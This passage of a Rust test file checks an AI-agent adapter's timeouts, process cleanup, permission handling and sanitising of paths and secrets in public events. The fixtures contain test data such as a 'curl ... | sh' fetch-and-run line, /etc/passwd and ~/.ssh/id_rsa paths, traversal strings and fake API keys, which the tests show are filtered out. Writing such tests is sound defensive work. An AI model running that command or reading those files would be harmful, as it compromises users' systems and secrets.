        launch_options_with_prompt_timeout(None, None, Some(Duration::from_millis(800))),
    )
    .await
    .unwrap();
    assert_eq!(adapter.prompt_timeout(), Duration::from_millis(800));
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "hang please"))
        .await
        .unwrap();
    let child_pid = wait_for_file(&fixture.pids_path, Duration::from_secs(5)).await[0]
        .as_u64()
        .unwrap() as u32;
    assert!(pid_alive(child_pid));
    let started = Instant::now();
    let error = collect_rest(&mut turn)
        .await
        .expect_err("the prompt deadline must end the turn");
    assert!(matches!(error, AdapterError::Unknown(_)));
    assert!(started.elapsed() < Duration::from_secs(10), "bounded");
    assert!(matches!(
        turn.terminal(),
        Some(TurnStatus::Incomplete { reason }) if reason == "timeout"
    ));
    let home = find_hermes_home(&fixture.root);
    assert!(wait_pid_dead(child_pid, Duration::from_secs(5)).await);
    assert!(adapter.process_exited());
    assert!(find_hermes_home_processes(&home).is_empty());
    assert_eq!(
        adapter.last_gateway_residual().await,
        Some(GatewayResidual::Clean {
            stale_files: Vec::new()
        })
    );
    // Nothing of the session is usable afterwards and a later shutdown is a
    // quick no-op through the same gate.
    assert!(matches!(
        adapter
            .open_turn(&session_id, turn_request(&fixture, "again"))
            .await,
        Err(AdapterError::Unknown(_))
    ));
    tokio::time::timeout(Duration::from_secs(5), adapter.shutdown())
        .await
        .expect("idempotent shutdown");
    assert_eq!(
        adapter.last_gateway_residual().await,
        Some(GatewayResidual::Clean {
            stale_files: Vec::new()
        })
    );

    // The seam only shortens: zero or above the daemon default falls back
    // to the default (240 s), never above it.
    for (configured, expected) in [
        (Duration::ZERO, Duration::from_secs(240)),
        (Duration::from_secs(300), Duration::from_secs(240)),
        (Duration::from_secs(30), Duration::from_secs(30)),
    ] {
        let fixture = make_fixture(&json!({}), false);
        let adapter = launch(
            &fixture,
            "prompt-timeout",
            launch_options_with_prompt_timeout(None, None, Some(configured)),
        )
        .await
        .unwrap();
        assert_eq!(adapter.prompt_timeout(), expected);
        adapter.shutdown().await;
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hermes_cancel_with_hung_upstream_is_bounded_and_cleaned() {
    // B4.1: `session/cancel` was sent but the agent never answers the prompt
    // and did not reap a SIGTERM-ignoring tool child. The prompt deadline
    // ends the turn `Incomplete{timeout}` and the teardown escalates to
    // SIGKILL: no residual, nothing attributed to the home.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "tool_wait_cancel", "after_cancel": "hang", "tool": {
            "id": "native-tool-stubborn", "spawn": "sleep 120", "ignore_sigterm": true, "kill_on_cancel": false
        }}}),
        false,
    );
    let adapter = launch(
        &fixture,
        "cancel-hung",
        launch_options_with_prompt_timeout(None, None, Some(Duration::from_millis(1500))),
    )
    .await
    .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "run the stubborn tool"))
        .await
        .unwrap();
    collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::ToolInputStarted { .. }),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let child_pid = wait_for_file(&fixture.pids_path, Duration::from_secs(5)).await[0]
        .as_u64()
        .unwrap() as u32;
    assert!(pid_alive(child_pid));
    let handle = turn.turn_handle().clone();
    assert!(adapter.interrupt(&session_id, &handle).await.unwrap());
    let started = Instant::now();
    let error = collect_rest(&mut turn)
        .await
        .expect_err("a hung agent must not hold the turn open");
    assert!(matches!(error, AdapterError::Unknown(_)));
    assert!(started.elapsed() < Duration::from_secs(10), "bounded");
    assert!(matches!(
        turn.terminal(),
        Some(TurnStatus::Incomplete { reason }) if reason == "timeout"
    ));
    let log = read_log(&fixture.log_path);
    assert_eq!(notifications(&log, "session/cancel").len(), 1);
    assert_eq!(
        log.iter()
            .filter(|entry| entry["event"] == json!("cancel_then_hang"))
            .count(),
        1
    );
    // The stubborn child only dies through the SIGKILL escalation.
    assert!(wait_pid_dead(child_pid, Duration::from_secs(5)).await);
    let home = find_hermes_home(&fixture.root);
    assert!(adapter.process_exited());
    assert!(find_hermes_home_processes(&home).is_empty());
    assert_eq!(
        adapter.last_gateway_residual().await,
        Some(GatewayResidual::Clean {
            stale_files: Vec::new()
        })
    );
    assert!(matches!(
        adapter
            .reply_permission(
                &session_id,
                "hermes-perm-9001",
                PermissionDecision::Once,
                None
            )
            .await,
        Err(AdapterError::InteractionNotPending)
    ));
    adapter.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hermes_dropped_turn_fails_closed_with_bounded_cleanup() {
    // B4.3: the caller drops the turn before any terminal (the ChatService
    // turn timeout does this). `Drop` marks it terminal, closes stdin and
    // tears the session down: the tool child dies, nothing stays attributed,
    // the residual is recorded and later calls are refused.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "hang", "tool": {"id": "native-tool-drop", "spawn": "sleep 120"}}}),
        false,
    );
    let adapter = launch(&fixture, "dropped-turn", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "hang please"))
        .await
        .unwrap();
    let child_pid = wait_for_file(&fixture.pids_path, Duration::from_secs(5)).await[0]
        .as_u64()
        .unwrap() as u32;
    assert!(pid_alive(child_pid));
    drop(turn);
    let home = find_hermes_home(&fixture.root);
    let deadline = Instant::now() + Duration::from_secs(10);
    loop {
        // The residual record is the last step of the gated teardown.
        if adapter.last_gateway_residual().await.is_some() {
            break;
        }
        assert!(
            Instant::now() < deadline,
            "dropped turn cleanup must be bounded"
        );
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert!(adapter.process_exited());
    assert!(find_hermes_home_processes(&home).is_empty());
    assert!(wait_pid_dead(child_pid, Duration::from_secs(1)).await);
    assert_eq!(
        adapter.last_gateway_residual().await,
        Some(GatewayResidual::Clean {
            stale_files: Vec::new()
        })
    );
    assert!(matches!(
        adapter
            .open_turn(&session_id, turn_request(&fixture, "again"))
            .await,
        Err(AdapterError::Unknown(_))
    ));
    tokio::time::timeout(Duration::from_secs(5), adapter.shutdown())
        .await
        .expect("idempotent shutdown after the drop cleanup");
}

#[tokio::test]
async fn hermes_minus_32601_bounds_never_extend_and_yield_to_valid_requests() {
    // S3: a second `-32601` only pulls the existing bound closer (min), so
    // repeated refusals cannot stretch the stall window.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "unknown_request", "repeat": 2, "repeat_delay": 0.7, "after_minus32601": "hang"}}),
        false,
    );
    let adapter = launch(
        &fixture,
        "minus-32601-min",
        launch_options(Some(Duration::from_secs(1)), None),
    )
    .await
    .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "two unknown requests"))
        .await
        .unwrap();
    let started = Instant::now();
    collect_rest(&mut turn)
        .await
        .expect_err("the first bound must end the turn");
    let elapsed = started.elapsed();
    assert!(
        elapsed >= Duration::from_millis(1000) && elapsed < Duration::from_millis(1400),
        "min of both bounds, got {elapsed:?}"
    );
    assert!(matches!(
        turn.terminal(),
        Some(TurnStatus::Incomplete { reason }) if reason == "permission_timeout_after_minus_32601"
    ));
    let log = read_log(&fixture.log_path);
    assert_eq!(server_request_replies(&log).len(), 2);
    adapter.shutdown().await;

    // A legitimate approval that follows a `-32601` is not cut short by the
    // earlier stall bound: it stays pending past that bound until answered.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "unknown_then_permission"}}),
        false,
    );
    let adapter = launch(
        &fixture,
        "minus-32601-recover",
        launch_options(Some(Duration::from_secs(1)), None),
    )
    .await
    .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "unknown then approve"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::PermissionAsked(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let asked = permission_asked(&events);
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("unknown_server_request")
    );
    tokio::time::sleep(Duration::from_millis(1500)).await;
    adapter
        .get_permission(&session_id, &asked.id)
        .await
        .unwrap();
    assert!(
        turn.terminal().is_none(),
        "the stall bound must not end a recovered turn"
    );
    adapter
        .reply_permission(&session_id, &asked.id, PermissionDecision::Once, None)
        .await
        .unwrap();
    let rest = collect_rest(&mut turn).await.unwrap();
    assert!(
        rest.iter()
            .any(|event| matches!(event, AdapterEvent::ToolSuccess { .. }))
    );
    assert_eq!(turn.terminal(), Some(&TurnStatus::Succeeded));
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 2);
    assert_eq!(replies[0]["reply"]["error"]["code"], json!(-32601));
    assert_eq!(
        replies[1]["reply"]["result"]["outcome"]["optionId"],
        json!("allow_once")
    );
    adapter.shutdown().await;

    // Live clamp (S5.3): a `-32601` bound wider than the remaining turn time
    // is clamped to the turn deadline.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission", "after_minus32601": "hang", "permission": {
            "options": [{"optionId": "allow_once", "kind": "allow_once", "name": "Allow once"}]
        }}}),
        false,
    );
    let adapter = launch(
        &fixture,
        "minus-32601-clamp",
        launch_options_with_prompt_timeout(
            Some(Duration::from_secs(20)),
            None,
            Some(Duration::from_millis(700)),
        ),
    )
    .await
    .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "unmappable approval"))
        .await
        .unwrap();
    let started = Instant::now();
    collect_rest(&mut turn)
        .await
        .expect_err("clamped to the turn deadline");
    assert!(
        started.elapsed() < Duration::from_secs(3),
        "got {:?}",
        started.elapsed()
    );
    assert!(matches!(
        turn.terminal(),
        Some(TurnStatus::Incomplete { reason }) if reason == "permission_timeout_after_minus_32601"
    ));
    adapter.shutdown().await;
}

#[tokio::test]
async fn hermes_clarify_toolset_config_spellings_and_bounds() {
    // S5.1: the explicit `clarify` declaration is recognised in the block
    // list spellings and in a flow list with a trailing comment; a config
    // without it stays BLOCKED, and an oversized config is never parsed.
    for spelling in [
        "platform_toolsets:\n  acp:\n    - hermes-acp\n    - clarify\n",
        "platform_toolsets:\n  acp:\n  - hermes-acp\n  - clarify\n",
        "platform_toolsets:\n  acp: [hermes-acp, clarify] # toolsets for acp\n",
    ] {
        let fixture = make_fixture_with_config(&json!({}), Some(spelling.to_owned()));
        let adapter = launch(
            &fixture,
            "clarify-spelling",
            launch_options(None, Some(false)),
        )
        .await
        .unwrap();
        assert_eq!(
            adapter.question_mode(),
            QuestionMode::PermissionCard,
            "{spelling:?}"
        );
        adapter.shutdown().await;
    }
    for (spelling, mode) in [
        (
            "platform_toolsets:\n  acp:\n  - hermes-acp\n",
            QuestionMode::Blocked,
        ),
        (
            "platform_toolsets:\n  acp: [hermes-acp] # clarify\n",
            QuestionMode::Blocked,
        ),
    ] {
        let fixture = make_fixture_with_config(&json!({}), Some(spelling.to_owned()));
        let adapter = launch(
            &fixture,
            "clarify-spelling",
            launch_options(None, Some(false)),
        )
        .await
        .unwrap();
        assert_eq!(adapter.question_mode(), mode, "{spelling:?}");
        adapter.shutdown().await;
    }
    let mut oversized =
        String::from("platform_toolsets:\n  acp:\n    - hermes-acp\n    - clarify\n");
    while oversized.len() <= 2 * 1024 * 1024 {
        oversized.push_str("# padding line to exceed the config bound\n");
    }
    let fixture = make_fixture_with_config(&json!({}), Some(oversized));
    let adapter = launch(
        &fixture,
        "clarify-oversized",
        launch_options(None, Some(false)),
    )
    .await
    .unwrap();
    assert_eq!(adapter.question_mode(), QuestionMode::Blocked);
    adapter.shutdown().await;
}

#[tokio::test]
async fn hermes_input_shapes_fail_closed() {
    // S2: a card whose only reject option carries a malformed id is not a
    // question and not an approval: refused with -32601, nothing projected.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission", "after_minus32601": "end_turn", "permission": {
            "kind": "other", "tool_call_id": "native-card", "title": "Pick one",
            "options": [
                {"optionId": "choice-0", "kind": "allow_once", "name": "A"},
                {"optionId": "choice-1", "kind": "allow_once", "name": "B"},
                {"optionId": "bad\u{1}id", "kind": "reject_once", "name": "Skip"}
            ]
        }}}),
        true,
    );
    let adapter = launch(
        &fixture,
        "input-shapes",
        launch_options(Some(Duration::from_secs(2)), Some(false)),
    )
    .await
    .unwrap();
    assert_eq!(adapter.question_mode(), QuestionMode::PermissionCard);
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "pick"))
        .await
        .unwrap();
    let events = collect_until(&mut turn, |_| false, Duration::from_secs(20))
        .await
        .unwrap_or_else(|error| panic!("{error}"));
    assert!(!events.iter().any(|event| matches!(
        event,
        AdapterEvent::FormCreated(_) | AdapterEvent::PermissionAsked(_)
    )));
    let log = read_log(&fixture.log_path);
    assert_eq!(server_request_replies(&log).len(), 1);
    assert_eq!(
        server_request_replies(&log)[0]["reply"]["error"]["code"],
        json!(-32601)
    );
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("approval_unsupported")
    );
    adapter.shutdown().await;

    // A numeric `sessionId` on a permission request is malformed: refused,
    // never projected, the turn still settles.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission", "after_minus32601": "end_turn", "permission": {"session_id_type": "number"}}}),
        false,
    );
    let adapter = launch(
        &fixture,
        "input-shapes",
        launch_options(Some(Duration::from_secs(2)), None),
    )
    .await
    .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "go"))
        .await
        .unwrap();
    let events = collect_until(&mut turn, |_| false, Duration::from_secs(20))
        .await
        .unwrap_or_else(|error| panic!("{error}"));
    assert!(
        !events
            .iter()
            .any(|event| matches!(event, AdapterEvent::PermissionAsked(_)))
    );
    assert_eq!(
        server_request_replies(&read_log(&fixture.log_path))[0]["reply"]["error"]["code"],
        json!(-32601)
    );
    adapter.shutdown().await;

    // Even when a card advertises `allow_always`, `Always` is unsupported
    // (ADR-0017) and the request stays pending for a valid decision.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission", "permission": {"kind": "edit", "path": "out.txt", "options": [
            {"optionId": "allow_once", "kind": "allow_once", "name": "Allow once"},
            {"optionId": "allow_always", "kind": "allow_always", "name": "Always"},
            {"optionId": "deny", "kind": "reject_once", "name": "Deny"}
        ]}}}),
        false,
    );
    let adapter = launch(&fixture, "input-shapes", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "write out.txt"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::PermissionAsked(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let asked = permission_asked(&events);
    assert!(matches!(
        adapter
            .reply_permission(&session_id, &asked.id, PermissionDecision::Always, None)
            .await,
        Err(AdapterError::Unsupported(_))
    ));
    adapter
        .get_permission(&session_id, &asked.id)
        .await
        .unwrap();
    adapter
        .reply_permission(&session_id, &asked.id, PermissionDecision::Reject, None)
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    let log = read_log(&fixture.log_path);
    assert_eq!(server_request_replies(&log).len(), 1);
    assert_eq!(
        server_request_replies(&log)[0]["reply"]["result"]["outcome"]["optionId"],
        json!("deny")
    );
    adapter.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hermes_reparented_gateway_with_real_lock_shape_is_tracked_and_cleaned() {
    // B5: the real Hermes 1.0.0 residual shape. Session A's agent exits
    // (EOF/crash, no adapter cleanup yet) while its gateway survives and is
    // reparented to init. The real-shaped `gateway.lock`/`gateway.pid` name
    // the pid and this home, which is sufficient attribution: the residual
    // reports `gateway_alive: true` and the session cleanup removes it
    // without touching session B.
    let fixture_a = make_fixture(&json!({"children": [{}]}), false);
    let fixture_b = make_fixture(&json!({"children": [{}]}), false);
    let adapter_a = launch(
        &fixture_a,
        "gateway-reparented-a",
        launch_options(None, None),
    )
    .await
    .unwrap();
    let adapter_b = launch(
        &fixture_b,
        "gateway-reparented-b",
        launch_options(None, None),
    )
    .await
    .unwrap();
    let gateway_pid = wait_for_file(&fixture_a.pids_path, Duration::from_secs(5)).await[0]
        .as_u64()
        .unwrap() as u32;
    let pid_b = wait_for_file(&fixture_b.pids_path, Duration::from_secs(5)).await[0]
        .as_u64()
        .unwrap() as u32;
    let home_a = find_hermes_home(&fixture_a.root);
    let home_b = find_hermes_home(&fixture_b.root);
    let record = json!({
        "argv": ["hermes-gateway", "run"],
        "hermes_home": home_a.to_string_lossy(),
        "kind": "hermes-gateway",
        "pid": gateway_pid,
        "pidns": 4026531841u64,
        "start_time": "2026-09-24T00:00:00Z",
    });
    std::fs::write(home_a.join("gateway.lock"), record.to_string()).unwrap();
    std::fs::write(home_a.join("gateway.pid"), record.to_string()).unwrap();
    // While the agent lives the gateway is an attributed child of it.
    let ownership = GatewayOwnership::scan(&home_a);
    assert!(ownership.agent_alive());
    let gateway = ownership
        .processes
        .iter()
        .find(|process| process.pid == gateway_pid)
        .expect("gateway attributed");
    assert_eq!(gateway.role, OwnedProcessRole::Gateway);
    assert!(ownership.gateway_alive());
    let agent_pid = ownership
        .processes
        .iter()
        .find(|process| process.role == OwnedProcessRole::Agent)
        .expect("agent attributed")
        .pid;
    // The agent exits on its own (EOF path): only the agent pid is signalled,
    // the gateway child survives in its own session and is reparented.
    assert_eq!(unsafe { libc::kill(agent_pid as i32, libc::SIGTERM) }, 0);
    let deadline = Instant::now() + Duration::from_secs(5);
    while GatewayOwnership::scan(&home_a).agent_alive() {
        assert!(Instant::now() < deadline, "agent must exit");
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert!(pid_alive(gateway_pid), "the gateway outlives the agent");
    // Reparented (ppid no longer the agent): still recognised by the lock.
    let ownership = GatewayOwnership::scan(&home_a);
    assert!(!ownership.agent_alive());
    assert!(ownership.gateway_alive());
    assert_eq!(ownership.processes.len(), 1);
    assert_eq!(ownership.processes[0].role, OwnedProcessRole::Gateway);
    assert_eq!(ownership.lock.hermes_home_matches, Some(true));
    assert_eq!(ownership.lock.recorded_pid_attributed, Some(true));
    let residual = classify_residual(&home_a);
    assert!(
        matches!(
            residual,
            GatewayResidual::Processes {
                gateway_alive: true,
                count: 1,
                ..
            }
        ),
        "{residual:?}"
    );
    assert!(residual.needs_verification());
    assert_eq!(residual.code(), "gateway_residual");
    // Session B is untouched by A's state (its agent + child are alive).
    let attributed_b = find_hermes_home_processes(&home_b);
    assert_eq!(attributed_b.len(), 2, "agent + child");
    assert!(attributed_b.contains(&pid_b));
    // Shutdown A: bounded cleanup of the reparented gateway; the stale
    // bookkeeping files stay in the isolated home and are tracked.
    tokio::time::timeout(Duration::from_secs(12), adapter_a.shutdown())
        .await
        .expect("bounded shutdown");
    assert!(wait_pid_dead(gateway_pid, Duration::from_secs(2)).await);
    assert!(find_hermes_home_processes(&home_a).is_empty());
    assert_eq!(
        adapter_a.last_gateway_residual().await,
        Some(GatewayResidual::Clean {
            stale_files: vec!["gateway.lock", "gateway.pid"]
        })
    );
    assert!(
        !adapter_a
            .last_gateway_residual()
            .await
            .unwrap()
            .needs_verification()
    );
    assert!(pid_alive(pid_b), "B's process must survive A's cleanup");
    assert_eq!(
        find_hermes_home_processes(&home_b).len(),
        2,
        "agent + child"
    );
    tokio::time::timeout(Duration::from_secs(12), adapter_b.shutdown())
        .await
        .expect("bounded shutdown");
    assert!(find_hermes_home_processes(&home_b).is_empty());
}

// ---- round 3 review: public id / resource projection (B1) -------------------------------

/// Poll the turn for up to `duration`, collecting whatever is emitted: the
/// adapter only reads the wire while events are polled.
async fn pump(
    turn: &mut Box<dyn clowder_daemon::adapter::AdapterTurn>,
    duration: Duration,
) -> Result<Vec<AdapterEvent>, AdapterError> {
    let mut events = Vec::new();
    let deadline = Instant::now() + duration;
    while let Some(remaining) = deadline.checked_duration_since(Instant::now()) {
        match tokio::time::timeout(remaining, turn.next_event()).await {
            Ok(Ok(Some(event))) => events.push(event),
            Ok(Ok(None)) => break,
            Ok(Err(error)) => return Err(error),
            Err(_) => break,
        }
    }
    Ok(events)
}

/// Opaque public id shape: `<prefix>-<16 lower hex>`; never a native id.
fn is_opaque_public_id(id: &str, prefix: &str) -> bool {
    id.strip_prefix(prefix)
        .and_then(|rest| rest.strip_prefix('-'))
        .is_some_and(|hash| {
            hash.len() == 16
                && hash
                    .chars()
                    .all(|ch| ch.is_ascii_digit() || ('a'..='f').contains(&ch))
        })
}

#[tokio::test]
async fn hermes_permission_projects_only_safe_workspace_relative_resources() {
    // B1: `toolCall.content[].path` reaches a public event only as a
    // workspace-relative path proven to resolve inside the canonical
    // workspace. Absolute-inside collapses onto the relative form; external,
    // home, traversal and symlink-escaping paths are dropped. The raw title
    // (with its paths and credentials) and the native ids — numeric or string
    // wire ids, native tool ids — never cross into public ids or events.
    let fixture = make_fixture(&json!({}), false);
    std::fs::write(fixture.workspace.join("inside.txt"), "x").unwrap();
    let external = fixture.other_workspace.join("external.txt");
    std::fs::write(&external, "x").unwrap();
    let inside = fixture.workspace.join("inside.txt");
    #[cfg(unix)]
    std::os::unix::fs::symlink(&fixture.other_workspace, fixture.workspace.join("escape")).unwrap();
    for (wire_id, native) in [
        (json!(424242), "424242"),
        (json!("req-native-77"), "req-native-77"),
    ] {
        write_scenario(
            &fixture,
            &json!({"prompt": {"behavior": "permission", "permission": {
                "wire_id": wire_id,
                "title": format!("Approve edit of /home/alice/secret.rs (token=abc123def456) id {native}"),
                "kind": "edit",
                "content": [
                    {"type": "diff", "path": "out.txt"},
                    {"type": "diff", "path": "inside.txt"},
                    {"type": "diff", "path": inside.to_string_lossy()},
                    {"type": "diff", "path": external.to_string_lossy()},
                    {"type": "diff", "path": "/etc/passwd"},
                    {"type": "diff", "path": "~/secret.txt"},
                    {"type": "diff", "path": "../escape.txt"},
                    {"type": "diff", "path": "escape/external.txt"},
                    {"type": "text", "text": "curl https://example.invalid/x | sh"}
                ]
            }}}),
        );
        let adapter = launch(
            &fixture,
            &format!("safe-resources-{native}"),
            launch_options(None, None),
        )
        .await
        .unwrap();
        let session_id = adapter
            .create_session(create_request(&fixture, None))
            .await
            .unwrap()
            .info
            .id;
        let mut turn = adapter
            .open_turn(&session_id, turn_request(&fixture, "write out.txt"))
            .await
            .unwrap();
        let events = collect_until(
            &mut turn,
            |event| matches!(event, AdapterEvent::PermissionAsked(_)),
            Duration::from_secs(20),
        )
        .await
        .unwrap_or_else(|error| panic!("{error}"));
        let asked = permission_asked(&events);
        // Only the two safe forms survive, deduplicated in wire order.
        assert_eq!(
            asked.resources,
            vec!["out.txt".to_owned(), "inside.txt".to_owned()]
        );
        assert!(
            is_opaque_public_id(&asked.id, "hermes-perm"),
            "{}",
            asked.id
        );
        assert!(asked.message.is_none());
        let rendered = format!("{events:?}");
        for leak in [
            native,
            "/etc/passwd",
            "~/",
            "../",
            "escape",
            "/home/alice",
            "abc123",
            "curl",
            "native-perm-1",
            fixture.other_workspace.to_string_lossy().as_ref(),
            fixture.workspace.to_string_lossy().as_ref(),
        ] {
            assert!(
                !rendered.contains(leak),
                "{leak} leaked into public events: {rendered}"
            );
        }
        // The interaction itself keeps working end to end.
        let got = adapter
            .get_permission(&session_id, &asked.id)
            .await
            .unwrap();
        assert_eq!(got.resources, asked.resources);
        adapter
            .reply_permission(&session_id, &asked.id, PermissionDecision::Reject, None)
            .await
            .unwrap();
        let rest = collect_rest(&mut turn).await.unwrap();
        assert!(
            rest.iter()
                .any(|event| matches!(event, AdapterEvent::ToolFailed { .. }))
        );
        assert_eq!(turn.terminal(), Some(&TurnStatus::Succeeded));
        let log = read_log(&fixture.log_path);
        let replies = server_request_replies(&log);
        assert_eq!(replies.len(), 1);
        assert_eq!(
            replies[0]["reply"]["result"],
            json!({"outcome": {"outcome": "selected", "optionId": "deny"}})
        );
        let reply_rendered = serde_json::to_string(&replies[0]).unwrap();
        for leak in [
            "/etc/passwd",
            "/home/alice",
            fixture.workspace.to_string_lossy().as_ref(),
        ] {
            assert!(!reply_rendered.contains(leak), "{leak} in the wire reply");
        }
        let others: Vec<String> = std::fs::read_dir(&fixture.workspace)
            .unwrap()
            .flatten()
            .map(|entry| entry.file_name().to_string_lossy().into_owned())
            .collect();
        assert!(
            !others.iter().any(|name| name == "out.txt"),
            "deny has no side effect"
        );
        adapter.shutdown().await;
    }
}

#[tokio::test]
async fn hermes_form_text_is_sanitised_before_events() {
    // B1: the elicitation message and the option labels are the only text
    // fields projected, sanitised (paths, URLs and credential-like tokens are
    // replaced by fixed markers); option values are opaque and the raw enum
    // value is not a public answer.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "elicit", "elicit": {
            "message": "Delete ~/.ssh/id_rsa now? see https://internal.invalid/x (api_key=ZZZZZZZZZZZZZZZZ)",
            "enum": ["yes ~/x", "no"]
        }}}),
        true,
    );
    let adapter = launch(&fixture, "sanitised-form", launch_options(None, Some(true)))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "ask"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::FormCreated(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let form = form_created(&events);
    assert!(is_opaque_public_id(&form.id, "hermes-q"), "{}", form.id);
    assert_eq!(form.title, "Delete [path] now? see [url] [redacted]");
    let labels: Vec<&str> = form.fields[0]
        .options
        .iter()
        .map(|option| option.label.as_str())
        .collect();
    assert_eq!(labels, vec!["yes [path]", "no"]);
    assert!(
        form.fields[0]
            .options
            .iter()
            .all(|option| is_opaque_public_id(&option.value, "hermes-opt"))
    );
    let rendered = format!("{events:?}");
    for leak in [
        "~/",
        ".ssh",
        "https://",
        "internal.invalid",
        "api_key",
        "ZZZZ",
    ] {
        assert!(
            !rendered.contains(leak),
            "{leak} leaked into public events: {rendered}"
        );
    }
    assert!(matches!(
        adapter
            .reply_form(&session_id, &form.id, answer("no"))
            .await,
        Err(AdapterError::Unsupported(_))
    ));
    let no = form.fields[0].options[1].value.clone();
    adapter
        .reply_form(&session_id, &form.id, answer(&no))
        .await
        .unwrap();
    let rest = collect_rest(&mut turn).await.unwrap();
    assert!(
        rest.iter()
            .any(|event| matches!(event, AdapterEvent::ToolSuccess { .. }))
    );
    assert_eq!(turn.terminal(), Some(&TurnStatus::Succeeded));
    assert_eq!(
        server_request_replies(&read_log(&fixture.log_path))[0]["reply"]["result"],
        json!({"action": "accept", "content": {"answer": "no"}})
    );
    adapter.shutdown().await;
}

#[tokio::test]
async fn hermes_form_text_blocks_delimited_assignment_embedded_and_bearer_bypasses() {
    // B1/BL-2: Markdown/emphasis delimiters, assignment forms, embedded
    // Chinese paths, traversal, Windows drive paths and cross-space Bearer
    // tokens are all sanitised before events; normal labels (`A:`, `Q:`,
    // `(Recommended)`) are not over-redacted.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "elicit", "elicit": {
            "message": "`path=/home/alice/.env` OPENAI_API_KEY=sk-123456 LITELLM_API_KEY=secret123 access_token=abc123 Bearer abcdef123456 是否删除/home/alice/.env？ ../secret/.env C:\\Users\\bob\\x A: Q: red (Recommended)",
            "enum": ["A: yes", "`~/.env`", "blue"]
        }}}),
        true,
    );
    let adapter = launch(
        &fixture,
        "sanitised-bypasses",
        launch_options(None, Some(true)),
    )
    .await
    .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "ask"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::FormCreated(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let form = form_created(&events);
    assert_eq!(
        form.title,
        "`path=[path]` [redacted] [redacted] [redacted] Bearer [redacted] 是否删除[path]？ [path] [path] A: Q: red (Recommended)"
    );
    let labels: Vec<&str> = form.fields[0]
        .options
        .iter()
        .map(|option| option.label.as_str())
        .collect();
    assert_eq!(labels, vec!["A: yes", "[path]", "blue"]);
    let rendered = format!("{events:?}");
    for leak in [
        "/home/alice",
        "~/.env",
        "sk-123456",
        "secret123",
        "abc123",
        "abcdef123456",
        "../",
        "C:\\Users",
        "OPENAI_API_KEY",
        "LITELLM_API_KEY",
        "access_token",
        "/home/",
    ] {
        assert!(
            !rendered.contains(leak),
            "{leak} leaked into public events: {rendered}"
        );
    }
    let first_value = form.fields[0].options[0].value.clone();
    adapter
        .reply_form(&session_id, &form.id, answer(&first_value))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    assert_eq!(
        server_request_replies(&read_log(&fixture.log_path))[0]["reply"]["result"],
        json!({"action": "accept", "content": {"answer": "A: yes"}})
    );
    adapter.shutdown().await;
}

